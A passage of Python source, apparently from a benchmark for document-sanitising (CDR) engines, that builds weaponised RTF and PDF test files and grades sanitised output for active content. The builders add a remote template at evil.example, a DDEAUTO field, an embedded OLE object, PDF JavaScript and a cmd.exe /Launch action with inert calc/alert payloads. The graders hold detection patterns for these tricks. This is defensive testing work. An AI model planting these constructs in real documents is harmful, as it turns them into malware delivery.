        with zipfile.ZipFile(tmp) as zin, zipfile.ZipFile(out_path, "w", zipfile.ZIP_DEFLATED) as zout:
            for item in zin.infolist():
                data = zin.read(item.filename)
                if item.filename == "docProps/core.xml":
                    data = re.sub(rb"<dc:creator>.*?</dc:creator>|<dc:creator\s*/>",
                                  b"<dc:creator>DOCX-COMPLEX-AUTHOR-CANARY</dc:creator>", data)
                zout.writestr(item, data)
    return out_path


def _ole1_embedded(class_name: str, native: bytes) -> bytes:
    """MS-OLEDS OLE1.0 EmbeddedObject header + native data (the \\objdata vehicle used by RTF exploits)."""
    cls = class_name.encode() + b"\x00"
    return (
        struct.pack("<I", 0x00000501) + struct.pack("<I", 2)
        + struct.pack("<I", len(cls)) + cls + struct.pack("<I", 0) + struct.pack("<I", 0)
        + struct.pack("<I", len(native)) + native
    )


def _make_weaponised_rtf(complex_docx: Path, out_path: Path) -> Path:
    with tempfile.TemporaryDirectory() as td:
        rtf = soffice_convert(complex_docx, Path(td) / "c.rtf", fmt="rtf")
        if rtf is None:
            raise RuntimeError("LibreOffice failed to produce the RTF case")
        text = rtf.read_text(encoding="latin-1")
    # Embedded OLE object carrying an OLE2 compound-file stub (class Excel.Sheet.8, the same vehicle used by
    # CVE-2017-11882 / CVE-2018-0802 style droppers). The DDE field and template point at inert targets.
    # NOTE: an OLE "Package" class object is quarantined on write by the host's Microsoft Defender, so it
    # cannot be used here; CDR engines must strip \\object/\\objdata regardless of class.
    cfb_stub = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 504
    ole_hex = _ole1_embedded("Excel.Sheet.8", cfb_stub).hex()
    ole_hex = "\n".join(ole_hex[i:i + 128] for i in range(0, len(ole_hex), 128))
    if "{\\info" in text:
        text = text.replace("{\\info", "{\\info{\\author RTF-AUTHOR-CANARY-314}{\\operator RTF-OPERATOR-CANARY}", 1)
    else:
        text = text.replace("{\\rtf1", "{\\rtf1{\\info{\\author RTF-AUTHOR-CANARY-314}{\\operator RTF-OPERATOR-CANARY}}", 1)
    payload = (
        "{\\*\\template https://evil.example/rtf-template.dot}"
        "\\pard\\plain {\\field{\\*\\fldinst DDEAUTO \"GANTRYBENCH\" \"canary-topic\" \"item1\"}{\\fldrslt Update}}\\par"
        "{\\object\\objemb\\objupdate{\\*\\objclass Excel.Sheet.8}\\objw1440\\objh480{\\*\\objdata\n"
        + ole_hex + "\n}}\\par\n"
    )
    idx = text.rstrip().rfind("}")
    text = text[:idx] + payload + text[idx:]
    out_path.write_bytes(text.encode("latin-1"))
    return out_path


def _js(writer: Any, code: str) -> Any:
    from pypdf.generic import DictionaryObject, NameObject, TextStringObject

    return writer._add_object(DictionaryObject({
        NameObject("/Type"): NameObject("/Action"),
        NameObject("/S"): NameObject("/JavaScript"),
        NameObject("/JS"): TextStringObject(code),
    }))


def _add_js_name_tree(writer: Any, code: str) -> None:
    """Document-level JavaScript via /Names /JavaScript (pypdf 7 removed PdfWriter.add_js)."""
    from pypdf.generic import ArrayObject, DictionaryObject, NameObject, TextStringObject

    root = writer._root_object
    names = root.get("/Names")
    names = names.get_object() if names is not None else DictionaryObject()
    names[NameObject("/JavaScript")] = DictionaryObject({
        NameObject("/Names"): ArrayObject([TextStringObject("bench_doc_js"), _js(writer, code)]),
    })
    root[NameObject("/Names")] = writer._add_object(names) if "/Names" not in root else root["/Names"]


def _make_encrypted_pdf(clean_pdf: Path, out_path: Path, user_pw: str) -> Path:
    from pypdf import PdfReader, PdfWriter
    from pypdf.generic import DictionaryObject, NameObject

    writer = PdfWriter(clone_from=PdfReader(str(clean_pdf)))
    writer._root_object[NameObject("/OpenAction")] = _js(writer, "app.alert('ENCRYPTED_OPENACTION_JS');")
    if not user_pw:
        _add_js_name_tree(writer, "app.alert('OWNER_ONLY_NAMETREE_JS');")
        writer.pages[0][NameObject("/AA")] = DictionaryObject({NameObject("/O"): _js(writer, "app.alert('PAGE_AA_JS');")})
    writer.add_metadata({"/Author": "PDF-HIDDEN-AUTHOR-CANARY"})
    writer.encrypt(user_password=user_pw, owner_password=BENCH_PDF_OWNER_PASSWORD, algorithm="AES-256")
    with open(out_path, "wb") as f:
        writer.write(f)
    return out_path


def _make_hidden_actions_pdf(clean_pdf: Path, out_path: Path) -> Path:
    from pypdf import PdfReader, PdfWriter
    from pypdf.generic import (ArrayObject, DecodedStreamObject, DictionaryObject, FloatObject,
                               NameObject, NumberObject, TextStringObject)

    writer = PdfWriter(clone_from=PdfReader(str(clean_pdf)))
    _add_js_name_tree(writer, "this.exportDataObject({cName:'run.bat', nLaunch:2});")
    page = writer.pages[0]
    page[NameObject("/AA")] = DictionaryObject({NameObject("/O"): _js(writer, "app.alert('PAGE_OPEN_AA');")})

    def link(rect: list[float], action: DictionaryObject) -> Any:
        return writer._add_object(DictionaryObject({
            NameObject("/Type"): NameObject("/Annot"),
            NameObject("/Subtype"): NameObject("/Link"),
            NameObject("/Rect"): ArrayObject([FloatObject(v) for v in rect]),
            NameObject("/Border"): ArrayObject([NumberObject(0), NumberObject(0), NumberObject(0)]),
            NameObject("/A"): action,
        }))

    launch = DictionaryObject({
        NameObject("/S"): NameObject("/Launch"),
        NameObject("/F"): TextStringObject("cmd.exe"),
        NameObject("/Win"): DictionaryObject({NameObject("/F"): TextStringObject("cmd.exe"),
                                              NameObject("/P"): TextStringObject("/c calc.exe")}),
    })
    uri = DictionaryObject({NameObject("/S"): NameObject("/URI"),
                            NameObject("/URI"): TextStringObject("https://www.example.gov.au/policy")})
    annots = page.get("/Annots")
    arr = ArrayObject(list(annots.get_object()) if annots is not None else [])
    arr.append(link([50, 50, 200, 70], launch))
    arr.append(link([50, 80, 200, 100], uri))
    page[NameObject("/Annots")] = arr
    writer.add_attachment("run.bat", b"@echo off\r\nREM GANTRY-BENCH-ATTACHMENT\r\ncalc.exe\r\n")
    xmp = DecodedStreamObject()
    xmp.set_data(
        b'<?xpacket begin="" id="W5M0MpCehiHzreSzNTczkc9d"?><x:xmpmeta xmlns:x="adobe:ns:meta/">'
        b'<rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#"><rdf:Description '
        b'xmlns:xmp="http://ns.adobe.com/xap/1.0/" xmp:CreatorTool="XMP-PDF-CREATOR-CANARY"/>'
        b'</rdf:RDF></x:xmpmeta><?xpacket end="w"?>'
    )
    xmp.update({NameObject("/Type"): NameObject("/Metadata"), NameObject("/Subtype"): NameObject("/XML")})
    writer._root_object[NameObject("/Metadata")] = writer._add_object(xmp)
    writer.add_metadata({"/Author": "PDF-HIDDEN-AUTHOR-CANARY"})
    with open(out_path, "wb") as f:
        writer.write(f)
    return out_path


# =============================================================================
# Independent forensic graders
# =============================================================================


def new_audit() -> dict[str, Any]:
    return {
        "output_present": True,
        "output_format": None,
        "valid_structure": True,
        "validity_notes": [],
        "active_threats": [],
        "residual_hygiene": [],
        "metadata_leaks": [],
        "features": {},
        "benign_features_lost": [],
        "visual_similarity_pct": None,
        "image_psnr_db": None,
        "text_recall_pct": None,
        "text_searchable": None,
        "evidence": {},
    }


def find_canaries(blob: bytes, where: str, res: dict[str, Any]) -> None:
    for c in CANARIES:
        if c.encode() in blob or c.encode("utf-16-le") in blob:
            tag = f"{c}@{where}"
            if tag not in res["metadata_leaks"]:
                res["metadata_leaks"].append(tag)


# ---------------------------------------------------------------- PDF


PDF_ACTIVE_ACTIONS = {"/Launch", "/SubmitForm", "/ImportData", "/GoToE", "/RichMediaExecute", "/Rendition"}


def audit_pdf(data: bytes, res: dict[str, Any], where: str = "", path: Optional[Path] = None) -> None:
    pre = f"{where}!" if where else ""
    if path is not None and HAS_QPDF:
        r = subprocess.run(["qpdf", "--check", str(path)], capture_output=True, timeout=60)
        if r.returncode not in (0, 3):
            r = subprocess.run(["qpdf", f"--password={BENCH_PDF_USER_PASSWORD}", "--check", str(path)],
                               capture_output=True, timeout=60)
        if r.returncode not in (0, 3):
            res["valid_structure"] = False
            res["validity_notes"].append(f"qpdf_check_rc={r.returncode}")

    sub = _run_pypdf_guarded(data, where)
    if "_guard_error" in sub:
        res["valid_structure"] = False
        res["validity_notes"].append(f"pypdf_guard:{sub['_guard_error']}")
        _pdf_raw_fallback(data, res, pre)
        return
    _merge_audit(res, sub)


# pypdf (all releases <= 7.4.2) can exhaust memory on a small crafted PDF via retained decoded
# streams (CVE-2026-156183 / GHSA-rvrg-hgq3-7xhv, fixed upstream in py-pdf/pypdf@2550097, unreleased).
# Untrusted PDFs are therefore only ever parsed by pypdf in a child process with a wall-clock
# timeout and a memory cap; a child that is killed or crashes degrades to the raw-token fallback.
PYPDF_GUARD_MEM_MB = int(os.environ.get("GANTRY_BENCH_PYPDF_MEM_MB", "1024"))
PYPDF_GUARD_TIMEOUT_S = int(os.environ.get("GANTRY_BENCH_PYPDF_TIMEOUT_S", "120"))
_PYPDF_MEM_EXIT = 86


def _pdf_raw_fallback(data: bytes, res: dict[str, Any], pre: str) -> None:
    """Grade without pypdf: raw active tokens count as active (cannot prove safe)."""
    for tok in (b"/JavaScript", b"/JS", b"/Launch", b"/OpenAction", b"/AA"):
        if tok in data:
            res["active_threats"].append(f"{pre}pdf_unparsed_raw_token:{tok.decode()}")
    find_canaries(data, f"{pre}pdf_raw", res)


def _run_pypdf_guarded(data: bytes, where: str) -> dict[str, Any]:
    """Run the pypdf object-graph walk in a resource-limited child; failures carry `_guard_error`."""
    cmd = [sys.executable, str(Path(__file__).resolve()), _PYPDF_WORKER_FLAG, str(PYPDF_GUARD_MEM_MB), where]
    try:
        r = subprocess.run(cmd, input=data, capture_output=True, timeout=PYPDF_GUARD_TIMEOUT_S)
    except subprocess.TimeoutExpired:
        return {"_guard_error": f"timeout>{PYPDF_GUARD_TIMEOUT_S}s"}
    if r.returncode == _PYPDF_MEM_EXIT or r.returncode < 0 or (r.returncode != 0 and b"MemoryError" in r.stderr):
        return {"_guard_error": f"memory>{PYPDF_GUARD_MEM_MB}MiB_or_killed(rc={r.returncode})"}
    if r.returncode != 0:
        return {"_guard_error": f"worker_rc={r.returncode}"}
    try:
        return json.loads(r.stdout)
    except ValueError:
        return {"_guard_error": "worker_bad_output"}


def _merge_audit(res: dict[str, Any], sub: dict[str, Any]) -> None:
    res["valid_structure"] = res["valid_structure"] and sub["valid_structure"]
    for k in ("validity_notes", "active_threats", "residual_hygiene"):
        res[k].extend(sub[k])
    for leak in sub["metadata_leaks"]:
        if leak not in res["metadata_leaks"]:
            res["metadata_leaks"].append(leak)
    for k, v in sub["features"].items():
        res["features"][k] = res["features"].get(k, 0) + v
    res["evidence"].update(sub["evidence"])


def _limit_own_memory(limit_mb: int) -> None:
    """Cap this process's memory: RLIMIT_AS where the OS enforces it, plus a peak-RSS watchdog
    (macOS refuses to lower RLIMIT_AS, so the watchdog is the effective cap there)."""
    import resource
    import threading

    limit = limit_mb << 20
    try:
        resource.setrlimit(resource.RLIMIT_AS, (limit, limit))
    except (ValueError, OSError):
        pass
    unit = 1 if sys.platform == "darwin" else 1024  # ru_maxrss: bytes on macOS, KiB on Linux

    def watch() -> None:
        while True:
            if resource.getrusage(resource.RUSAGE_SELF).ru_maxrss * unit > limit:
                os._exit(_PYPDF_MEM_EXIT)
            time.sleep(0.02)

    threading.Thread(target=watch, daemon=True).start()


def _pypdf_worker(mem_mb: int, where: str) -> int:
    _limit_own_memory(mem_mb)
    data = sys.stdin.buffer.read()
    res = new_audit()
    try:
        _audit_pdf_pypdf(data, res, where)
    except MemoryError:
        os._exit(_PYPDF_MEM_EXIT)
    sys.stdout.write(json.dumps(res, default=str))
    return 0


def _audit_pdf_pypdf(data: bytes, res: dict[str, Any], where: str) -> None:
    """pypdf object-graph walk. Only call on untrusted input via _run_pypdf_guarded."""
    from pypdf import PdfReader
    from pypdf.generic import ArrayObject, DictionaryObject, IndirectObject, StreamObject

    pre = f"{where}!" if where else ""
    try:
        reader = PdfReader(io.BytesIO(data), strict=False)
        if reader.is_encrypted:
            res["residual_hygiene"].append(f"{pre}pdf_output_still_encrypted")
            if not reader.decrypt(""):
                if reader.decrypt(BENCH_PDF_USER_PASSWORD):
                    res["evidence"]["pdf_needs_open_password"] = True
                else:
                    res["active_threats"].append(f"{pre}pdf_encrypted_unverifiable")
                    return
        pages = len(reader.pages)
    except Exception as e:  # unparsable: fall back to raw tokens, graded as active (cannot prove safe)
        res["valid_structure"] = False
        res["validity_notes"].append(f"pypdf_failed:{type(e).__name__}")
        _pdf_raw_fallback(data, res, pre)
        return

    feats = res["features"]
    feats["pdf_pages"] = feats.get("pdf_pages", 0) + pages
    feats.setdefault("uri_links", 0)

    def resolve(o: Any) -> Any:
        try:
            return o.get_object() if isinstance(o, IndirectObject) else o
        except Exception:
            return None

    def collect(start: list[Any]) -> tuple[set, list]:
        seen: set = set()
        dicts: list = []
        stack = list(start)
        while stack:
            o = stack.pop()
            if isinstance(o, IndirectObject):
                key = (o.idnum, o.generation)
                if key in seen:
                    continue
                seen.add(key)
                o = resolve(o)
                if o is None:
                    continue
            if isinstance(o, DictionaryObject):
                dicts.append(o)
                if len(dicts) > 200000:
                    break
                for k, v in o.items():
                    if k in ("/Parent", "/P"):
                        continue
                    stack.append(v)
            elif isinstance(o, ArrayObject):
                stack.extend(o)
        return seen, dicts

    reach_keys, reach_dicts = collect([reader.trailer.get("/Root"), reader.trailer.get("/Info")])
    all_ids: list = []
    for gen, d in reader.xref.items():
        all_ids += [(i, gen) for i in d]
    all_ids += [(i, 0) for i in reader.xref_objStm]
    orphans = [IndirectObject(i, g, reader) for (i, g) in all_ids if (i, g) not in reach_keys and i != 0]
    _, orphan_dicts_all = collect(orphans)
    reach_ids = {id(d) for d in reach_dicts}
    orphan_dicts = [d for d in orphan_dicts_all if id(d) not in reach_ids]

    def js_text(d: Any) -> str:
        js = resolve(d.get("/JS"))
        if isinstance(js, StreamObject):
            try:
                return js.get_data().decode("latin-1", errors="replace")
            except Exception:
                return "<undecodable-js-stream>"
        return str(js) if js is not None else ""

    def classify(d: Any, active: bool) -> None:
        sink = res["active_threats"] if active else res["residual_hygiene"]
        suffix = "" if active else "(orphan/unreachable)"
        s = resolve(d.get("/S"))
        if s == "/JavaScript" or "/JS" in d:
            if js_text(d).strip():
                sink.append(f"{pre}pdf_javascript{suffix}")
            else:
                res["residual_hygiene"].append(f"{pre}pdf_empty_js_shell")
        elif s in PDF_ACTIVE_ACTIONS:
            sink.append(f"{pre}pdf_action:{s}{suffix}")
        elif s == "/GoToR":
            sink.append(f"{pre}pdf_remote_goto{suffix}")
        elif s == "/URI" and active:
            feats["uri_links"] += 1
        if resolve(d.get("/Type")) == "/EmbeddedFile":
            sink.append(f"{pre}pdf_embedded_file_payload{suffix}")
        if "/XFA" in d:
            sink.append(f"{pre}pdf_xfa_form{suffix}")
        if resolve(d.get("/Subtype")) in ("/RichMedia", "/Movie", "/Sound", "/Screen", "/3D"):
            sink.append(f"{pre}pdf_rich_media:{resolve(d.get('/Subtype'))}{suffix}")
        if isinstance(d, StreamObject):
            try:
                find_canaries(d.get_data(), f"{pre}pdf_stream", res)
            except Exception:
                pass
        for v in d.values():
            v = resolve(v)
            if isinstance(v, (str, bytes)):
                find_canaries(v.encode("utf-8", "replace") if isinstance(v, str) else v, f"{pre}pdf_object", res)

    for d in reach_dicts:
        classify(d, active=True)
    for d in orphan_dicts:
        classify(d, active=False)
    res["evidence"][f"{pre}pdf_reachable_dicts"] = len(reach_dicts)
    res["evidence"][f"{pre}pdf_orphan_dicts"] = len(orphan_dicts)


# ---------------------------------------------------------------- OOXML

REL_NS = "{http://schemas.openxmlformats.org/package/2006/relationships}"
W_NS = "{http://schemas.openxmlformats.org/wordprocessingml/2006/main}"
R_NS = "{http://schemas.openxmlformats.org/officeDocument/2006/relationships}"
ACTIVE_EXTERNAL_REL_TYPES = ("attachedTemplate", "oleObject", "frame", "subDocument", "externalLinkPath",
                             "aFChunk", "package", "control")


def _live_target(t: Optional[str]) -> bool:
    t = (t or "").strip()
    return bool(t) and not t.startswith("#") and t.lower() not in ("about:blank", "none", "null")


def _rels_source_dir(rels_name: str) -> str:
    # word/_rels/document.xml.rels -> word/ ; _rels/.rels -> ""
    d = rels_name.rsplit("_rels/", 1)[0]
    return d


def _norm_part(base: str, target: str) -> str:
    if target.startswith("/"):
        return target.lstrip("/")
    parts: list[str] = []
    for seg in (base + target).split("/"):
        if seg == "..":
            if parts:
                parts.pop()
        elif seg and seg != ".":
            parts.append(seg)
    return "/".join(parts)


def audit_ooxml(data: bytes, res: dict[str, Any], where: str = "") -> None:
    pre = f"{where}!" if where else ""
    feats = res["features"]
    try:
        zf = zipfile.ZipFile(io.BytesIO(data))
        if zf.testzip() is not None:
            res["valid_structure"] = False
            res["validity_notes"].append("zip_crc_error")
    except Exception as e:
        res["valid_structure"] = False
        res["active_threats"].append(f"{pre}ooxml_unopenable:{type(e).__name__}")
        return
    names = set(zf.namelist())
    lower_names = {n.lower(): n for n in names}
    linked_vba = False
    ext_links = 0
    for n in names:
        raw = zf.read(n)
        find_canaries(raw, f"{pre}{n}", res)
        if not n.endswith(".rels"):
            continue
        try:
            root = ET.fromstring(raw)
        except ET.ParseError:
            res["validity_notes"].append(f"rels_parse_error:{n}")
            continue
        base = _rels_source_dir(n)
        for rel in root.iter(f"{REL_NS}Relationship"):
            rtype = rel.get("Type", "").rsplit("/", 1)[-1]
            target = rel.get("Target", "")
            external = rel.get("TargetMode", "") == "External"
            if rtype == "vbaProject":
                if _norm_part(base, target).lower() in lower_names:
                    linked_vba = True
                    res["active_threats"].append(f"{pre}ooxml_vba_project_linked:{n}")
                else:
                    res["residual_hygiene"].append(f"{pre}ooxml_dangling_vba_relationship:{n}")
                continue
            if not external:
                if rtype in ("oleObject", "control", "activeXControlBinary"):
                    if _norm_part(base, target).lower() in lower_names:
                        res["active_threats"].append(f"{pre}ooxml_embedded_{rtype}:{n}")
                continue
            if rtype == "hyperlink":
                if _live_target(target):
                    ext_links += 1
                else:
                    res["residual_hygiene"].append(f"{pre}ooxml_neutralised_hyperlink_shell:{n}")
            elif rtype in ACTIVE_EXTERNAL_REL_TYPES:
                if _live_target(target):
                    res["active_threats"].append(f"{pre}ooxml_live_external_{rtype}:{n}->{target}")
                else:
                    res["residual_hygiene"].append(f"{pre}ooxml_neutralised_external_{rtype}(Target={target!r}):{n}")
            else:
                if _live_target(target):
                    res["residual_hygiene"].append(f"{pre}ooxml_external_resource_{rtype}:{n}")
    feats["external_hyperlinks"] = feats.get("external_hyperlinks", 0) + ext_links
    for n in names:
        if n.lower().endswith("vbaproject.bin") and not linked_vba:
            res["residual_hygiene"].append(f"{pre}ooxml_orphan_vbaProject_part(inert carrier):{n}")
    if HAS_OLETOOLS:
        try:
            vp = VBA_Parser(f"{where or 'doc'}.zip", data=data)
            res["evidence"][f"{pre}olevba_detects_vba"] = bool(vp.detect_vba_macros())
            vp.close()
        except Exception:
            res["evidence"][f"{pre}olevba_detects_vba"] = None
    try:
        ct = zf.read("[Content_Types].xml")
        if b"macroEnabled" in ct and not linked_vba:
            res["residual_hygiene"].append(f"{pre}ooxml_macroEnabled_content_type_without_vba")
    except KeyError:
        res["valid_structure"] = False
        res["validity_notes"].append("missing_content_types")
    if "word/document.xml" in names:
        try:
            doc = ET.fromstring(zf.read("word/document.xml"))
            feats["tables"] = feats.get("tables", 0) + sum(1 for _ in doc.iter(f"{W_NS}tbl"))
            anchors = sum(1 for h in doc.iter(f"{W_NS}hyperlink") if h.get(f"{W_NS}anchor"))
            feats["internal_hyperlinks"] = feats.get("internal_hyperlinks", 0) + anchors
            instr = " ".join(t.text or "" for t in doc.iter(f"{W_NS}instrText"))
            instr += " " + " ".join(f.get(f"{W_NS}instr", "") for f in doc.iter(f"{W_NS}fldSimple"))
            if re.search(r"\bDDE(AUTO)?\b", instr):
                res["active_threats"].append(f"{pre}ooxml_dde_field")
            if re.search(r"\bINCLUDE(TEXT|PICTURE)\b[^\n]*(https?:|\\\\)", instr, re.I):
                res["active_threats"].append(f"{pre}ooxml_include_external_field")
        except ET.ParseError:
            res["valid_structure"] = False
            res["validity_notes"].append("document_xml_parse_error")
    formulas = 0
    for n in names:
        if n.startswith("xl/worksheets/") and n.endswith(".xml"):
            formulas += len(re.findall(rb"<(?:\w+:)?f[ >]", zf.read(n)))
        if n.startswith("xl/externalLinks/") and b"ddeLink" in zf.read(n):
            res["active_threats"].append(f"{pre}xlsx_dde_link:{n}")
    if formulas:
        feats["formulas"] = feats.get("formulas", 0) + formulas


# ---------------------------------------------------------------- RTF


def audit_rtf(data: bytes, res: dict[str, Any], where: str = "") -> None:
    pre = f"{where}!" if where else ""
    feats = res["features"]
    find_canaries(data, f"{pre}rtf", res)
    if HAS_OLETOOLS:
        try:
            p = RtfObjParser(data)
            p.parse()
            for o in p.objects:
                if o.is_ole:
                    cls = (o.class_name or b"").decode("latin-1", "replace").rstrip("\x00")
                    pkg = f" package={o.filename!r}" if o.is_package else ""
                    res["active_threats"].append(f"{pre}rtf_embedded_ole:{cls}{pkg}")
                elif o.rawdata:
                    res["residual_hygiene"].append(f"{pre}rtf_objdata_non_ole_blob({len(o.rawdata)}B)")
        except Exception as e:
            res["validity_notes"].append(f"rtfobj_failed:{type(e).__name__}")
    text = data.decode("latin-1", errors="replace")
    ext_links = 0
    for m in re.finditer(r"\\fldinst", text):
        chunk = text[m.end():m.end() + 400]
        instr = re.sub(r"\\[a-zA-Z]+-?\d* ?|[{}]", " ", chunk.split("\\fldrslt")[0])
        instr = " ".join(instr.split())
        if re.match(r"(DDE|DDEAUTO)\b", instr, re.I):
            res["active_threats"].append(f"{pre}rtf_dde_field")
        elif re.match(r"(INCLUDETEXT|INCLUDEPICTURE|IMPORT)\b.*(https?:|\\\\)", instr, re.I):
            res["active_threats"].append(f"{pre}rtf_include_external_field")
        elif re.match(r"HYPERLINK\b", instr, re.I) and re.search(r"https?:", instr):
            ext_links += 1
    feats["external_hyperlinks"] = feats.get("external_hyperlinks", 0) + ext_links
    if re.search(r"\\ddeauto\b", text):
        res["active_threats"].append(f"{pre}rtf_raw_ddeauto_control_word")
    for m in re.finditer(r"\{\\\*\\template\s+([^}]*)\}", text):
        if re.search(r"https?:|\\\\", m.group(1)):
            res["active_threats"].append(f"{pre}rtf_remote_template")
        else:
            res["residual_hygiene"].append(f"{pre}rtf_template_shell")
    if re.search(r"\\object\b", text) and not any("rtf_embedded_ole" in t for t in res["active_threats"]):
        res["residual_hygiene"].append(f"{pre}rtf_object_group_shell")
    feats["tables"] = feats.get("tables", 0) + (1 if "\\trowd" in text else 0)


# ---------------------------------------------------------------- HTML / SVG (DOM aware)

URL_ATTRS = {"href", "xlink:href", "src", "action", "formaction", "data", "poster", "background",
             "lowsrc", "dynsrc", "codebase", "to", "values", "from", "by"}
EXEC_SCHEMES = ("javascript:", "vbscript:", "livescript:", "data:text/html", "data:application/xhtml")


def norm_url(v: str) -> str:
    v = v.strip("".join(chr(i) for i in range(0, 33)))
    v = re.sub(r"[\t\n\r]", "", v)
    return v.lower()


class MarkupAuditor(HTMLParser):
    """Classifies markup into active (executable) vs inert residue. Entities are decoded by the
    parser exactly as a browser would before URL scheme checks."""

    def __init__(self, pre: str) -> None:
        super().__init__(convert_charrefs=True)
        self.pre = pre
        self.active: list[str] = []
        self.residual: list[str] = []
        self.text: list[str] = []
        self.ext_links = 0
        self.script: Optional[dict[str, Any]] = None
        self.style_buf: Optional[list[str]] = None
        self.fo_depth = 0
        self.fo_active_before = 0

    def _a(self, s: str) -> None:
        self.active.append(self.pre + s)

    def _r(self, s: str) -> None:
        self.residual.append(self.pre + s)

    def _css(self, css: str, where: str) -> None:
        c = re.sub(r"\s+", "", css.lower())
        if "javascript:" in c or "expression(" in c or "-moz-binding" in c or "behavior:" in c:
            # Only legacy IE / pre-Quantum Gecko execute script from CSS; not exploitable in current browsers.
            self._r(f"css_script_legacy_browsers_only:{where}")
        elif "@import" in c or "url(http" in c or "url(\"http" in c or "url('http" in c or "url(//" in c:
            self._r(f"css_external_resource:{where}")

    def _tag(self, tag: str, attrs: list[tuple[str, Optional[str]]], selfclosing: bool) -> None:
        a = {k: (v or "") for k, v in attrs}
        for name, val in a.items():
            if name.startswith("on") and len(name) > 2:
                (self._a if val.strip() else self._r)(f"event_handler:{tag}@{name}" + ("" if val.strip() else "(empty)"))
            if name in URL_ATTRS:
                parts = val.split(";") if name == "values" else [val]
                for p in parts:
                    n = norm_url(p)
                    if n.startswith(EXEC_SCHEMES):
                        self._a(f"exec_uri:{tag}@{name}")
                    elif n.startswith(("http:", "https:", "//", "ftp:")):
                        if tag == "a" and name in ("href", "xlink:href"):
                            self.ext_links += 1
                        elif tag not in ("iframe", "frame", "object", "embed", "applet", "script"):
                            self._r(f"external_resource:{tag}@{name}")
            if name == "style":
                self._css(val, f"{tag}@style")
            if name == "srcdoc" and val.strip():
                self._a(f"iframe_srcdoc:{tag}")
        if tag == "script":
            body_src = a.get("src") or a.get("href") or a.get("xlink:href")
            if selfclosing:
                (self._a if (body_src or "").strip() else self._r)(
                    "script_with_src" if (body_src or "").strip() else "empty_script_shell")
            else:
                self.script = {"src": body_src or "", "buf": []}
        elif tag in ("iframe", "frame"):
            src = norm_url(a.get("src", ""))
            if src and src != "about:blank":
                self._a(f"{tag}_with_src")
            else:
                self._r(f"{tag}_shell")
        elif tag in ("object", "embed", "applet"):
            if (a.get("data") or a.get("src") or a.get("code") or "").strip():
                self._a(f"plugin_embed:{tag}")
            else:
                self._r(f"plugin_shell:{tag}")
        elif tag == "meta" and a.get("http-equiv", "").lower() == "refresh":
            m = re.search(r"url\s*=\s*(.*)", a.get("content", ""), re.I)
            tgt = norm_url(m.group(1).strip("'\"")) if m else ""
            if tgt.startswith(EXEC_SCHEMES):
                self._a("meta_refresh_exec_uri")
            elif tgt:
                self._r("meta_refresh_redirect")
        elif tag == "base" and norm_url(a.get("href", "")).startswith(("http", "//")):
            self._r("base_href_external")
        elif tag == "style" and not selfclosing:
            self.style_buf = []
        elif tag == "foreignobject" and not selfclosing:
            if self.fo_depth == 0:
                self.fo_active_before = len(self.active)
            self.fo_depth += 1

    def handle_starttag(self, tag: str, attrs: list) -> None:
        self._tag(tag, attrs, selfclosing=False)

    def handle_startendtag(self, tag: str, attrs: list) -> None:
        self._tag(tag, attrs, selfclosing=True)

    def handle_endtag(self, tag: str) -> None:
        if tag == "script" and self.script is not None:
            self._finish_script()
        elif tag == "style" and self.style_buf is not None:
            self._css("".join(self.style_buf), "style_element")
            self.style_buf = None
        elif tag == "foreignobject" and self.fo_depth:
            self.fo_depth -= 1
            if self.fo_depth == 0:
                if len(self.active) > self.fo_active_before:
                    self._a("foreignObject_with_executable_content")
                else:
                    self._r("foreignObject_inert")

    def _finish_script(self) -> None:
        body = "".join(self.script["buf"]).strip()
        body = re.sub(r"^<!\[CDATA\[|\]\]>$", "", body).strip()
        if body or self.script["src"].strip():
            self._a("script_element")
        else:
            self._r("empty_script_shell")
        self.script = None

    def handle_data(self, data: str) -> None:
        if self.script is not None:
            self.script["buf"].append(data)
            return
        if self.style_buf is not None:
            self.style_buf.append(data)
            return
        self.text.append(data)
        if "javascript:" in data.lower():
            self._r("inert_text_mention_of_javascript_uri")

    def close(self) -> None:
        super().close()
        if self.script is not None:
            self._finish_script()


def audit_markup(data: bytes, fmt: str, res: dict[str, Any], where: str = "") -> None:
    pre = f"{where}!" if where else ""
    text = data.decode("utf-8", errors="replace")
    if fmt == "svg":
        try:
            ET.fromstring(data)
        except ET.ParseError as e:
            res["valid_structure"] = False
            res["validity_notes"].append(f"svg_not_well_formed:{e}")
    p = MarkupAuditor(pre)
    p.feed(text)
    p.close()
    res["active_threats"] += p.active
    res["residual_hygiene"] += p.residual
    res["features"]["external_hyperlinks"] = res["features"].get("external_hyperlinks", 0) + p.ext_links
    res["evidence"][f"{pre}markup_text"] = " ".join(" ".join(p.text).split())[:2000]
    find_canaries(data, f"{pre}{fmt}", res)


# ---------------------------------------------------------------- XML


def audit_xml(data: bytes, res: dict[str, Any], where: str = "") -> None:
    pre = f"{where}!" if where else ""
    text = data.decode("utf-8", errors="replace")
    no_comments = re.sub(r"<!--.*?-->", "", text, flags=re.S)
    m = re.search(r"<!DOCTYPE\s+[^\s\[>]+\s*((?:SYSTEM|PUBLIC)\s+[^\[>]*)?\s*(\[(.*?)\])?\s*>", no_comments, re.S | re.I)
    if m:
        ext_dtd, subset = m.group(1), m.group(3) or ""
        ents = re.findall(r"<!ENTITY\s+(%\s*)?([^\s>]+)\s+(SYSTEM|PUBLIC)?", subset)
        if ext_dtd and ext_dtd.strip():
            res["active_threats"].append(f"{pre}xml_external_dtd")
        for pct, name, kind in ents:
            res["active_threats"].append(
                f"{pre}xml_entity_decl:{'parameter ' if pct else ''}{name}{' (external XXE)' if kind else ' (internal)'}")
        if not ext_dtd and not ents:
            res["residual_hygiene"].append(f"{pre}xml_empty_doctype_shell")
    elif "<!DOCTYPE" in text:
        res["residual_hygiene"].append(f"{pre}xml_doctype_inside_comment_or_malformed")
    find_canaries(data, f"{pre}xml", res)
    try:
        root = ET.fromstring(data)
        res["evidence"][f"{pre}xml_text"] = " ".join(" ".join(root.itertext()).split())[:2000]
    except ET.ParseError as e:
        res["valid_structure"] = False
        res["validity_notes"].append(f"xml_not_well_formed:{e}")


# ---------------------------------------------------------------- Images


def _jpeg_end(data: bytes) -> Optional[int]:
    i = 2
    n = len(data)
    while i + 4 <= n:
        if data[i] != 0xFF:
            return None
        marker = data[i + 1]
        if marker == 0xD9:
            return i + 2
        if 0xD0 <= marker <= 0xD7 or marker == 0x01:
            i += 2
            continue
        seglen = struct.unpack(">H", data[i + 2:i + 4])[0]
        i += 2 + seglen
        if marker == 0xDA:  # entropy-coded scan follows
